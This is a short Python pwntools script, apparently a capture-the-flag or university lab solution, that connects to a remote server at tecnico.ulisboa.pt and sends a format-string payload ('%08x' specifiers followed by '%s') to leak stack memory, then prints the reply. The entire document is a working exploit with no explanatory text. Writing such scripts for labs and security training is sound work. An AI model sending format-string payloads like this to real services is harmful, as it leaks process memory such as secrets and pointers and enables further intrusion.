from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23191

s = remote(SERVER, PORT, timeout=9999)
s.sendline(b"%08x.%08x.%08x.%08x.%08x.%08x.%s")
response = s.recvline()
print(response)

s.close()
